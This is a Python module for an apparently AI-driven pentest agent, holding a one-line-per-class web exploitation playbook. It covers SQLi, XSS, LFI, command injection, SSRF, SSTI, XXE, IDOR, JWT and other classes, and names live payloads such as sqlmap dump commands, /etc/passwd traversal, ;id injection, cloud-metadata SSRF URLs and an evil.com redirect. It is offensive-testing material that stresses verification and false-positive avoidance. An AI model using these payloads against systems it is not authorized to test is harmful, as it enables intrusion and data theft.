"""
Curated pentest knowledge base (expert playbook) — knowledge injected in one go.

For each vulnerability class: how to DETECT it, how to actually EXPLOIT it, how to
VERIFY it is real (prove impact), and the common FALSE POSITIVE to avoid. This makes
the worker exploit *correctly* instead of blindly firing tools, and stops it from
recording the classic false positives. Retrieved compactly into the prompt.
"""

from __future__ import annotations

# One dense, high-signal line per category: DETECT | EXPLOIT | VERIFY | FP-to-avoid.
PLAYBOOK: dict[str, str] = {
    "sqli":
        "SQLi | detect: append ' and \"  , try ' OR '1'='1 / error-based EXTRACTVALUE|CONVERT|CAST / boolean & time-based (SLEEP). "
        "exploit: sqlmap -u URL --batch --dbs --dump -p PARAM ; manual UNION SELECT ; stacked queries on mssql/postgres. "
        "verify: EXTRACT a real value (db version, a table/column, a row) — NOT a bare response-size diff. "
        "FP: size diff on dynamic pages (tokens/timestamps) is NOT SQLi; require extracted data.",
    "xss":
        "XSS | detect: reflect a UNIQUE canary (e.g. zzx1337) in the param, check it appears UNENCODED in an HTML/JS context. "
        "exploit: <script>alert(document.domain)</script> , event handlers, attribute-break \"><svg onload=...>. "
        "verify: canary runs / renders unescaped in text_html context (browser_xss for DOM). "
        "FP: payload merely reflected but HTML-encoded, or in a non-executing context = NOT XSS.",
    "lfi":
        "LFI/path-traversal | detect: ?page=/?file=/?template= with ../ . "
        "exploit: ../../../../etc/passwd (Linux) or ..\\..\\windows\\win.ini / boot.ini (Windows) ; php://filter, log poisoning->RCE. "
        "verify: file CONTENTS returned (root:x:0:0 / [extensions]). FP: wrong OS path (never /etc/passwd on IIS/Windows).",
    "rce":
        "RCE/command-injection | detect: ; | && $() `` in params that reach a shell. "
        "exploit: ;id , |whoami , $(sleep 5) (time-based), OOB DNS/HTTP callback. "
        "verify: command OUTPUT (uid=/root/hostname) or an OOB interaction. FP: reflected payload without execution.",
    "command_injection": "see rce",
    "ssrf":
        "SSRF | detect: url=/uri=/callback=/webhook=/image= params. "
        "exploit: http://127.0.0.1/ , cloud metadata 169.254.169.254/latest/meta-data/ , internal ports, file:// , gopher://. "
        "verify: internal/metadata content returned OR OOB hit — NOT just a 200 with a normal page. "
        "FP: any >0-byte response is NOT proof; need internal data or a control-diff.",
    "ssti":
        "SSTI | detect: inject {{7*7}} ${7*7} #{7*7} <%=7*7%> in a param that renders a template. "
        "exploit: Jinja2 {{config}} / {{''.__class__...}} -> RCE ; Freemarker/Velocity/ERB variants. "
        "verify: the MATH is evaluated (49) AND the raw expression is gone. FP: 49 appearing naturally on the page.",
    "xxe":
        "XXE | detect: endpoints accepting XML (Content-Type: application/xml). "
        "exploit: <!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]> ... &e; ; blind XXE -> OOB. "
        "verify: file contents in response or OOB hit. FP: XML echoed without entity expansion.",
    "idor":
        "IDOR/BOLA | detect: numeric/UUID object IDs in path/params (?id=, /users/5). "
        "exploit: change the ID to another user's; test as TWO accounts (A cannot read B). "
        "verify: you access ANOTHER user's data. FP: same data / access-denied is NOT IDOR.",
    "bola": "see idor",
    "deserialization":
        "Insecure deserialization | detect: base64 blobs, __VIEWSTATE, Java rO0AB, PHP O:, pickle. "
        "exploit: ysoserial (Java), phpggc (PHP), ViewState (badsecrets), pickle __reduce__. "
        "verify: gadget triggers RCE/OOB. FP: presence of a serialized blob alone is not exploitable.",
    "jwt":
        "JWT | detect: eyJ... tokens. exploit: alg=none, weak HMAC secret (crack), kid injection, alg confusion RS->HS. "
        "verify: forge a token the server ACCEPTS (e.g. admin). FP: token merely present.",
    "auth":
        "Auth/logic | detect: login, password-reset, MFA, role checks. exploit: default creds (admin/admin), user enum, "
        "reset-token abuse, forced browsing to admin pages, mass-assignment (role=admin). verify: privilege gained.",
    "csrf":
        "CSRF | detect: state-changing POST without a CSRF token / SameSite. exploit: cross-site form auto-submit. "
        "verify: action executes cross-origin with the victim session. FP: token present & validated = not CSRF.",
    "cors":
        "CORS | detect: Access-Control-Allow-Origin reflecting arbitrary Origin + Allow-Credentials:true. "
        "verify: reflected attacker origin WITH credentials. FP: ACAO:* without credentials is low/none.",
    "open_redirect":
        "Open redirect | detect: ?url=/next=/return=. exploit: inject //evil.com or https://evil.com as the value. "
        "verify: 30x Location goes to attacker host. FP: redirect stays on same origin.",
    "file_upload":
        "Unrestricted upload | detect: file upload forms/endpoints. exploit: upload .php/.aspx/.jsp (or bypass: .php.jpg, "
        "double ext, magic bytes, .htaccess), then execute it. verify: your code RUNS on the server. FP: upload accepted but not executable.",
    "nosql_injection":
        "NoSQL injection | detect: JSON/params to Mongo etc. exploit: {\"$ne\":null} , {\"$gt\":\"\"} , [$where]. "
        "verify: auth bypass / data returned that shouldn't be. FP: normal error.",
    "prototype_pollution":
        "Prototype pollution (Node) | detect: JSON merge endpoints. exploit: {\"__proto__\":{\"x\":\"y\"}} or ?a[__proto__][x]=y. "
        "verify: a global property is polluted (gadget). FP: input reflected without pollution.",
    "graphql":
        "GraphQL | detect: /graphql. exploit: introspection {__schema{...}} , batching/alias DoS, field suggestion, "
        "IDOR via node(id:). verify: introspection enabled or unauthorized data. Introspection-on is itself a finding.",
    "race_condition":
        "Race condition | detect: limited actions (coupon, withdraw, vote). exploit: fire N parallel requests (single-packet). "
        "verify: the limit is exceeded (double-spend). FP: normal sequential behaviour.",
}

# The high-impact categories always worth surfacing during exploitation.
CORE = ["sqli", "xss", "lfi", "rce", "ssrf", "ssti", "idor", "file_upload", "deserialization", "auth"]


def get_playbook(categories: list[str], limit: int = 10) -> str:
    """Return compact playbook lines for the given categories (deduped, resolved aliases)."""
    seen, lines = set(), []
    for c in categories:
        c = (c or "").lower().strip()
        entry = PLAYBOOK.get(c, "")
        if entry == "see rce":
            c, entry = "rce", PLAYBOOK["rce"]
        if entry == "see idor":
            c, entry = "idor", PLAYBOOK["idor"]
        if entry and c not in seen:
            seen.add(c)
            lines.append(f"  - {entry}")
        if len(lines) >= limit:
            break
    return "\n".join(lines)


def core_playbook() -> str:
    """The exploitation cheat-sheet for the most impactful vuln classes."""
    return get_playbook(CORE)
